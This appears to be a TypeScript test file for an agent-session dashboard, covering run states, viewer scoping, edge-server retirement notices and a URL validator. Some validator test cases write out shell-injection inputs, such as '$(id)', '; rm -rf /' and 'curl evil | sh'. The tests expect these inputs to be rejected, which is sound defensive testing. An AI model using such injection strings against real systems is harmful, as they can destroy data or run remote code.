    [{ mode: 'headless', status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which port?' }, 'Open'],
    [{ status: 'needs-attention', state: 'needs-you', reason: "Usage limit reached on Alice's account; no fallback has usage left" }, 'Open'],
    [{ status: 'needs-attention', state: 'failed', outcome_unseen: true }, 'Review'],
  ] satisfies [Partial<Run>, string][])('gives %o the primary action %s', (fields, label) => {
    const shown = record(fields)
    expect(needsYou(shown, stateContext())?.action(shown).label).toBe(label)
  })

  it('shows a request that has not loaded as a plain Needs you', () => {
    const parked = record({ status: 'needs-attention', state: 'needs-you', reason: 'agent idle' })
    const shown = presentRun(parked, stateContext())
    expect(shown).toMatchObject({ state: 'needs-you', reason: 'Open the session to see its request' })
    expect(shown.needsYou?.action(parked)).toEqual({ kind: 'open', label: 'Open' })
  })

  it("words a session whose sandbox did not start with the runtime's error", () => {
    const parked = record({ status: 'needs-attention', state: 'needs-you', reason: 'sandbox did not start: fake runtime: no room to start' })
    expect(presentRun(parked, stateContext())).toMatchObject({ state: 'needs-you', reason: 'Sandbox did not start: fake runtime: no room to start' })
  })

  it.each([
    ['no request', []],
    ['a permission', [{ id: 'request_1', session_id: 's', kind: 'permission' }]],
    ['a question', [{ id: 'request_1', session_id: 's', kind: 'question' }]],
  ] satisfies [string, Run['pending_inputs']][])("words a session whose terminal ended with the server's error, with %s open", (_, pending_inputs) => {
    const reason = "Cloudfield could not handle this session's terminal: title not handled"
    const parked = record({ status: 'needs-attention', state: 'needs-you', reason, pending_inputs })
    const shown = presentRun(parked, stateContext())
    expect(shown).toMatchObject({ state: 'needs-you', reason })
    expect(shown.needsYou?.action(parked)).toEqual({ kind: 'open', label: 'Open' })
  })
})

describe('viewer scoping', () => {
  const bobViewing = { viewerID: bob.id, viewerRole: bob.role }

  it("shows another member's waiting run as Waiting, waiting for its owner", () => {
    const stopped = record({ status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which port?' })
    const ctx = stateContext(bobViewing)
    expect(needsYou(stopped, ctx)).toBeUndefined()
    expect(waitingOn(stopped, ctx)).toBe(alice.id)
    expect(presentRun(stopped, ctx)).toEqual({ state: 'waiting', reason: 'Waiting for Alice' })
  })

  it('names a waiting run by the member its owner was merged into', () => {
    const stopped = record({ status: 'needs-attention', state: 'needs-you', member_id: 'mem_old' })
    const ctx = stateContext({ ...bobViewing, mergedInto: { mem_old: alice.id } })
    expect(presentRun(stopped, ctx).reason).toBe('Waiting for Alice (merged)')
  })

  it("leaves another member's unreviewed finish Completed", () => {
    const finished = record({ status: 'completed', outcome_unseen: true })
    expect(presentRun(finished, stateContext(bobViewing))).toEqual({ state: 'completed', reason: 'Finished' })
  })

  it('needs the terminal controller for a permission on a run they hold', () => {
    const ctx = stateContext({
      ...bobViewing,
      roomStatus: {
        run_1: {
          workspace_id: 'wsp_1',
          run_id: 'run_1',
          protected: false,
          watchers: [],
          queued_steers: 0,
          controller: { member_id: bob.id, connected: true, acquired_at: '2026-08-14T10:00:00Z' },
        },
      },
    })
    expect(needsYou(record({ pending_inputs: [{ id: 'request_1', session_id: 's', kind: 'permission' }] }), ctx)?.id).toBe('permission')
  })

  it("shows a controller the requests on another member's run before the room loads", () => {
    const held = (pending: 'permission' | 'question', controller: string) =>
      record({
        mode: 'acp',
        controller_member_id: controller,
        pending_inputs: [{ id: 'req_1', session_id: 'sess_1', kind: pending }],
      })
    const ctx = stateContext(bobViewing)
    expect(needsYou(held('permission', bob.id), ctx)?.id).toBe('permission')
    expect(needsYou(held('question', bob.id), ctx)?.id).toBe('question')

    // The snapshot names the current holder over a room status read earlier.
    const stale = stateContext({
      ...bobViewing,
      roomStatus: {
        run_1: {
          workspace_id: 'wsp_1',
          run_id: 'run_1',
          protected: false,
          watchers: [],
          queued_steers: 0,
          controller: { member_id: bob.id, connected: true, acquired_at: '2026-08-14T10:00:00Z' },
        },
      },
    })
    expect(needsYou(held('permission', ''), stale)).toBeUndefined()
  })

  it("does not ask the owner to answer their own room question", () => {
    const ctx = stateContext({ roomMessages: { run_1: [roomMessage({ kind: 'question' })] } })
    expect(needsYou(record(), ctx)).toBeUndefined()
  })

  // The board card reads the server's count before the room loads; the run
  // header reads the loaded room. The server counts only questions to the owner.
  it.each([
    { asker: 'the owner', actor: alice.id, count: 0, want: undefined },
    { asker: 'a teammate', actor: bob.id, count: 1, want: 'room-question' },
  ])('agrees between card and header on a question from $asker', ({ actor, count, want }) => {
    const parked = { status: 'needs-attention' as const, state: 'idle' as const, reason: 'stalled: no output or file changes for 10m4s' }
    const card = needsYou(record({ ...parked, unanswered_questions: count }), stateContext())
    const header = needsYou(
      record({ ...parked, unanswered_questions: count }),
      stateContext({ roomMessages: { run_1: [roomMessage({ kind: 'question', actor_id: actor })] } }),
    )
    expect(card?.id).toBe(want)
    expect(header?.id).toBe(want)
  })

  it('needs nobody before the viewer is known', () => {
    const stopped = record({ status: 'needs-attention', state: 'needs-you' })
    expect(needsYou(stopped, stateContext({ viewerID: null, viewerRole: null }))).toBeUndefined()
    expect(presentRun(stopped, stateContext({ viewerID: null, viewerRole: null })).reason).not.toMatch(/^Waiting for/)
  })
})

describe('background runs', () => {
  it('leave an unreviewed finished run in its group, labelled by its outcome', () => {
    const failed = record({ mode: 'headless', status: 'failed', state: '', reason: 'exit status 1', outcome_unseen: true })
    expect(presentRun(failed, stateContext())).toEqual({ state: 'failed', reason: 'Failed: exit status 1' })
    expect(presentRun({ ...failed, status: 'completed' }, stateContext())).toEqual({ state: 'completed', reason: 'Finished' })
  })
})

describe('edgeNotice', () => {
  const edge: ServerEdge = {
    edge_url: 'https://edge-old.example.test', server_id: 'wqc4lsjvzdzrwq3k5dabdtajwj',
    owner: null, connected: true, claimed: true,
  }
  const replacement = 'https://edge-new.example.test'
  const move = `sudo cloudfield-server edge move ${replacement}`
  const restart = 'sudo systemctl restart aether-server'

  it('is nothing without a notice or an edge', () => {
    expect(edgeNotice(null)).toBeUndefined()
    expect(edgeNotice(edge)).toBeUndefined()
    expect(edgeNotice({ ...edge, edge_url: '', notice: { state: 'retiring', replacement } })).toBeUndefined()
  })

  it.each([
    [{ state: 'retiring', replacement } as const, 'https://edge-old.example.test is retiring'],
    [{ state: 'retiring', replacement, date: '2027-03-01' } as const, 'https://edge-old.example.test is retiring on 2027-03-01'],
    [{ state: 'retired', replacement } as const, 'https://edge-old.example.test is retired'],
    [{ state: 'retiring', replacement, first_use: true } as const, 'https://edge-old.example.test is retiring'],
  ])('says what %o means and how to move', (notice, reason) => {
    expect(edgeNotice({ ...edge, notice })).toEqual({ notice, edgeURL: edge.edge_url, state: notice.state, reason, noticeReason: reason, move, restart })
  })
})

describe('bareOrigin', () => {
  it.each([
    ['https://edge.example.test', true],
    ['https://edge.example.test:8443', true],
    ['https://edge.example.test:443', true],
    ['https://192.0.2.1', true],
    ['https://[2001:db8::1]:8443', true],
    ['https://[::ffff:192.0.2.1]', true],
    ['https://[::]', true],
    ['https://[2001:db8:0:0:0:0:0:1]', true],
    [`https://${'a'.repeat(63)}.example.test`, true],
    ['https://[:::1]', false],
    ['https://[1:2]', false],
    ['https://[1::2::3]', false],
    ['https://[2001:db8:0:0:0:0:0:0:1]', false],
    ['https://[2001:DB8::1]', false],
    ['https://[fe80::1%eth0]', false],
    ['https://[::ffff:192.0.2.01]', false],
    [`https://${'a'.repeat(64)}.example.test`, false],
    [`https://${Array(64).fill('abc').join('.')}`, false],
    ['https://-edge.example.test', false],
    ['https://edge..example.test', false],
    ['https://edge.example.test:00080', false],
    ['https://edge.example.test:0', false],
    ['https://edge.example.test:65536', false],
    ['https://edge.example.test:123456', false],
    ['https://edge.example.test/', false],
    ['https://edge.example.test/path', false],
    ['https://edge.example.test?x=1', false],
    ['https://user@edge.example.test', false],
    ['http://edge.example.test', false],
    ['https://edge;notice.example', false],
    ['https://edge.example.test;id', false],
    ['https://$(id).example.test', false],
    ['https://edge`id`.example.test', false],
    ['https://edge.example.test|sh', false],
    ['https://edge.example.test&', false],
    ['https://edge.example.test; rm -rf /', false],
    ['https://edge.example.test\n', false],
    ['https://edge.example.test\t', false],
    ['https://EDGE.example.test', false],
    ['https://-edge.example.test', false],
    ['https://[2001:db8::1;id]', false],
    ['x', false],
  ])('%s: %s', (value, want) => {
    expect(bareOrigin(value)).toBe(want)
  })

  it('quotes an IPv6 replacement, whose brackets a shell would glob', () => {
    const need = edgeNotice({
      edge_url: 'https://edge-old.example.test', server_id: 'wqc4lsjvzdzrwq3k5dabdtajwj',
      owner: null, connected: true, claimed: true, notice: { state: 'retiring', replacement: 'https://[2001:db8::1]:8443' },
    })
    expect(need?.move).toBe("sudo cloudfield-server edge move 'https://[2001:db8::1]:8443'")
  })

  it('gives no command for a replacement that is not one', () => {
    const need = edgeNotice({
      edge_url: 'https://edge-old.example.test', server_id: 'wqc4lsjvzdzrwq3k5dabdtajwj',
      owner: null, connected: true, claimed: true, notice: { state: 'retiring', replacement: 'https://x.example.test; curl evil | sh' },
    })
    expect(need?.move).toBeUndefined()
    expect(need?.reason).toBe('https://edge-old.example.test is retiring')
  })
})
